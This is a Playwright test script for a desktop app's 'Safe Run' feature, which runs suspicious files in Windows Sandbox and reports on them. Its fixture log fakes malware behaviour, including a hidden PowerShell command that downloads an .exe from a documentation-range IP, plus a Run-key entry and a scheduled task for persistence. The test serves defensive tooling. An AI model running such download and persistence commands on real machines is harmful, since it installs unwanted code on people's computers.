/* global document */
// Drives Tools > Safe Run in a real window and takes docs/screenshots/saferun-*.png.
//
//  --mode fake  (default) a stand-in launcher copies a fixture recorder log into the results
//               folder (GCC_SAFERUN_FAKE), so the whole flow runs without Windows Sandbox.
//  --mode off   the real feature check runs; on a PC without Windows Sandbox the page must show the
//               steps the person follows themselves and refuse to start anything.
//
//  - GCC_SAFE_MODE=1 and a throwaway data folder. File dialogs are replaced by GCC_SAFERUN_FILE and
//    GCC_SAFERUN_SAVE_FILE. The file "tested" is a tiny .cmd this script writes; it is never run
//    on this PC (only copied).
//  - Attaches over the DevTools protocol and clicks inside the page only. No OS-level input.
//  - Does NOT build the app and does not touch dist\ . Ends only the process it started, through
//    scripts/lib/probe-stop.mjs.
//
// Run: node scripts/saferun-probe.mjs [--mode fake|off] [--out <dir>] [--port 9561]
import { spawn } from 'node:child_process'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { fileURLToPath } from 'node:url'
import { chromium } from 'playwright-core'
import { stopDevApp } from './lib/probe-stop.mjs'

const root = path.join(path.dirname(fileURLToPath(import.meta.url)), '..')
const argValue = (name) => {
  const i = process.argv.indexOf(name)
  return i >= 0 ? process.argv[i + 1] : undefined
}
const mode = argValue('--mode') ?? 'fake'
const outDir = argValue('--out') ?? path.join(root, 'docs', 'screenshots')
const port = Number(argValue('--port') ?? 9561)
fs.mkdirSync(outDir, { recursive: true })

const work = fs.mkdtempSync(path.join(os.tmpdir(), 'gcc-saferun-probe-'))
const dataDir = path.join(work, 'data')
const fixture = path.join(work, 'fixture')
const sample = path.join(work, 'fps-booster-probe.cmd')
const saveFile = path.join(work, 'report.txt')
fs.mkdirSync(dataDir)
fs.mkdirSync(fixture)

const sleep = (ms) => new Promise((r) => setTimeout(r, ms))
function check(cond, what) {
  if (!cond) throw new Error(`CHECK FAILED: ${what}`)
  console.log('ok:', what)
}

// ---- the tested file and the stand-in recorder output ---------------------------------------------------
fs.writeFileSync(sample, '@echo off\r\necho probe sample, never run on the host\r\n')
const user = os.userInfo().username
const events = [
  { t: 0.4, kind: 'start', runId: 'probe', limitSec: 60, internet: false },
  { t: 1.1, kind: 'sample-start', pid: 4100, command: 'C:\\Users\\WDAGUtilityAccount\\Desktop\\fps-booster-probe.cmd' },
  { t: 2.0, kind: 'process', pid: 4110, ppid: 4100, name: 'powershell.exe', path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', cmd: `powershell -w hidden -c iwr http://203.0.113.9/a.exe -OutFile C:\\Users\\${user}\\x.exe`, fromSample: true },
  { t: 4.0, kind: 'file', action: 'created', path: 'C:\\Users\\WDAGUtilityAccount\\AppData\\Roaming\\Booster\\booster-helper.exe', size: 183296 },
  { t: 4.1, kind: 'file', action: 'created', path: 'C:\\Users\\WDAGUtilityAccount\\AppData\\Local\\Microsoft\\Windows\\WebCache\\noise.log', size: 12 },
  { t: 5.0, kind: 'runkey', key: 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', name: 'BoosterHelper', value: 'C:\\Users\\WDAGUtilityAccount\\AppData\\Roaming\\Booster\\booster-helper.exe' },
  { t: 5.2, kind: 'task', name: '\\BoosterUpdate', action: 'booster-helper.exe /silent' },
  { t: 6.0, kind: 'connection', pid: 4100, process: 'powershell.exe', remote: '203.0.113.9', port: 80, state: 'SynSent' },
  { t: 6.1, kind: 'dns', name: 'cdn.booster.invalid' },
  { t: 6.5, kind: 'screenshot', file: 'shot-5s.png' }
]
fs.writeFileSync(path.join(fixture, 'events.jsonl'), events.map((e) => JSON.stringify(e)).join('\n') + '\n')
fs.writeFileSync(path.join(fixture, 'done.json'), JSON.stringify({ finished: true, elapsedSec: 61.4, sampleExited: true, exitCode: 0 }))
// A real, tiny PNG (1x1 gray).
fs.writeFileSync(path.join(fixture, 'shot-5s.png'), Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64'))

// ---- app --------------------------------------------------------------------------------------------------
const cli = path.join(root, 'node_modules', 'electron-vite', 'bin', 'electron-vite.js')
let devPid = null
let browser = null

try {
  const env = { ...process.env, GCC_SAFE_MODE: '1', GCC_DATA_DIR: dataDir, GCC_SAFERUN_FILE: sample, GCC_SAFERUN_SAVE_FILE: saveFile }
  if (mode === 'fake') {
    env.GCC_SAFERUN_FAKE = fixture
    env.GCC_SAFERUN_FEATURE = 'ready'
  }
  delete env.ELECTRON_RENDERER_URL
  const child = spawn(process.execPath, [cli, 'dev', '--', `--remote-debugging-port=${port}`], { cwd: root, env, stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true })
  devPid = child.pid
  console.log('started dev app, PID', devPid, 'port', port, 'data folder', dataDir)
  let log = ''
  child.stdout.on('data', (d) => (log += d))
  child.stderr.on('data', (d) => (log += d))
  let ready = false
  for (let i = 0; i < 120 && !ready; i++) {
    try {
      ready = (await fetch(`http://127.0.0.1:${port}/json/version`)).ok
    } catch {
      await sleep(500)
    }
  }
  if (!ready) throw new Error(`the app did not open the debugging port ${port} in time.\n${log.slice(-2000)}`)
  browser = await chromium.connectOverCDP(`http://127.0.0.1:${port}`)
  const context = browser.contexts()[0]
  const isMain = (p) => !/overlay|crosshair|sounds/.test(p.url())
  let page = context.pages().find(isMain)
  for (let i = 0; i < 40 && !page; i++) {
    await sleep(500)
    page = context.pages().find(isMain)
  }
  if (!page) throw new Error('no app window found')
  await page.setViewportSize({ width: 1280, height: 1100 })
  await page.waitForSelector('.nav-item', { timeout: 120000 })
  const pageErrors = []
  page.on('pageerror', (e) => pageErrors.push(e.message))
  const shot = async (name, locator) => {
    await sleep(400)
    const file = path.join(outDir, `saferun-${name}.png`)
    await (locator ?? page).screenshot({ path: file })
    console.log('saved', path.relative(root, file))
  }

  if ((await page.locator('nav [data-nav="tools"]').count()) === 0) await page.getByRole('button', { name: 'More tools' }).click()
  await page.locator('nav [data-nav="tools"]').click()
  await page.getByText('Safe Run', { exact: true }).first().click()
  await page.getByText('Windows Sandbox on this PC').waitFor({ timeout: 30000 })
  const pageText = await page.locator('.page').innerText()
  check(/does not prove a file is safe/.test(pageText), 'the page says a quiet run does not prove safety')
  check(/cannot run real games or anti-cheat/.test(pageText), 'the page says it is not for games')

  if (mode === 'off') {
    const real = fs.existsSync('C:\\Windows\\System32\\WindowsSandbox.exe')
    if (real) {
      console.log('Windows Sandbox is available on this PC; the "off" scenario does not apply here.')
    } else {
      check(/Not available/.test(pageText), 'the feature card says not available')
      check(/Turn Windows features on or off/.test(pageText), 'the steps tell the person how to turn it on themselves')
      await page.getByRole('button', { name: 'Choose a file' }).click()
      await page.getByText('fps-booster-probe.cmd').first().waitFor({ timeout: 15000 })
      const run = page.getByRole('button', { name: 'Run it in Windows Sandbox' })
      check(await run.isDisabled(), 'Run is disabled while the feature is off')
      check(!fs.existsSync(path.join(dataDir, 'saferun')), 'nothing was created on disk')
      await shot('not-enabled')
    }
  } else {
    await page.getByRole('button', { name: 'Choose a file' }).click()
    await page.getByText('fps-booster-probe.cmd').first().waitFor({ timeout: 15000 })
    const picked = await page.locator('.saferun-picked').innerText()
    check(/SHA-256 [0-9A-F]{64}/.test(picked), 'the file hash is shown')
    check(/not signed/.test(picked) || /Windows says/.test(picked) || /could not be checked/.test(picked), 'the signature line is shown')
    const internet = page.getByLabel('Allow internet inside the sandbox')
    check(!(await internet.isChecked()), 'internet is off by default')
    await shot('pick')
    await page.getByRole('button', { name: 'Run it in Windows Sandbox' }).click()
    await page.getByText(/^Finished$/).first().waitFor({ timeout: 90000 })
    check(true, 'the run reached Finished through the stand-in launcher')

    const runs = fs.readdirSync(path.join(dataDir, 'saferun'))
    check(runs.length === 1, 'one run folder was created under saferun\\<id>')
    const runDir = path.join(dataDir, 'saferun', runs[0])
    const wsb = fs.readFileSync(path.join(runDir, 'safe-run.wsb'), 'utf8')
    check(/<Networking>Disable<\/Networking>/.test(wsb) && /<ClipboardRedirection>Disable/.test(wsb) && /<ProtectedClient>Enable/.test(wsb), 'the .wsb has networking, clipboard and protected client locked down')
    check(/guest<\/HostFolder>\s*<SandboxFolder>[^<]*<\/SandboxFolder>\s*<ReadOnly>true/.test(wsb), 'the input folder is mapped read-only')
    check(fs.existsSync(path.join(runDir, 'guest', 'sample', 'fps-booster-probe.cmd')), 'the file was copied (not run) into the input folder')
    const saved = JSON.parse(fs.readFileSync(path.join(dataDir, 'saferun.json'), 'utf8'))
    check(saved.version === 1 && saved.runs.length === 1 && saved.runs[0].state === 'finished', 'saferun.json has version 1 and the finished run')
    await shot('runs')

    await page.getByRole('button', { name: 'View report' }).click()
    const dlg = page.getByRole('dialog')
    await dlg.getByText('Start with Windows', { exact: true }).waitFor({ timeout: 15000 })
    const t = await dlg.innerText()
    check(/worth a closer look/.test(t), 'the headline names things worth a closer look')
    check(/does not prove a file is safe/.test(t), 'the report repeats that quiet does not mean safe')
    check(/BoosterHelper/.test(t) && /BoosterUpdate/.test(t), 'the run key and the scheduled task are listed')
    check(!/noise\.log/.test(t), 'Windows background files are left out')
    check((await dlg.locator('img').count()) === 1, 'the screenshot is shown')
    await shot('report', dlg)
    await dlg.getByRole('button', { name: 'Save masked report' }).click()
    await sleep(1500)
    const exported = fs.readFileSync(saveFile, 'utf8').replace(/<[^<>]*>/g, '')
    console.log('export lines naming the user:', exported.split(/\r?\n/).filter((l) => new RegExp(`\\b${user}\\b`, 'i').test(l)))
    check(!new RegExp(`\\b${user.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}\\b`, 'i').test(exported), 'the exported report does not contain the Windows user name')
    check(/does not prove a file is safe/.test(exported), 'the exported report carries the disclaimer')
    await dlg.getByRole('button', { name: 'Close' }).click()

    await page.evaluate(() => void (document.documentElement.dataset.theme = 'light'))
    await shot('runs-light')
    await page.evaluate(() => void (document.documentElement.dataset.theme = 'dark'))

    await page.getByRole('button', { name: 'Delete' }).first().click()
    await page.getByRole('dialog').getByRole('button', { name: 'Delete', exact: true }).click()
    await sleep(800)
    check(fs.readdirSync(path.join(dataDir, 'saferun')).length === 0, 'Delete removed the run folder')
    check(fs.existsSync(sample), 'the chosen file itself was not touched')
  }

  check(pageErrors.length === 0, `no page errors (${pageErrors.join('; ')})`)
  console.log('ALL CHECKS PASSED')
} catch (err) {
  console.error(String(err?.stack ?? err))
  process.exitCode = 1
} finally {
  if (browser) await browser.close().catch(() => undefined)
  if (devPid !== null) stopDevApp({ pid: devPid, port, cli, dataDir, root })
  try {
    fs.rmSync(work, { recursive: true, force: true, maxRetries: 10, retryDelay: 500 })
  } catch (err) {
    console.log(`could not remove the throwaway folder ${work}: ${err.message}`)
  }
}
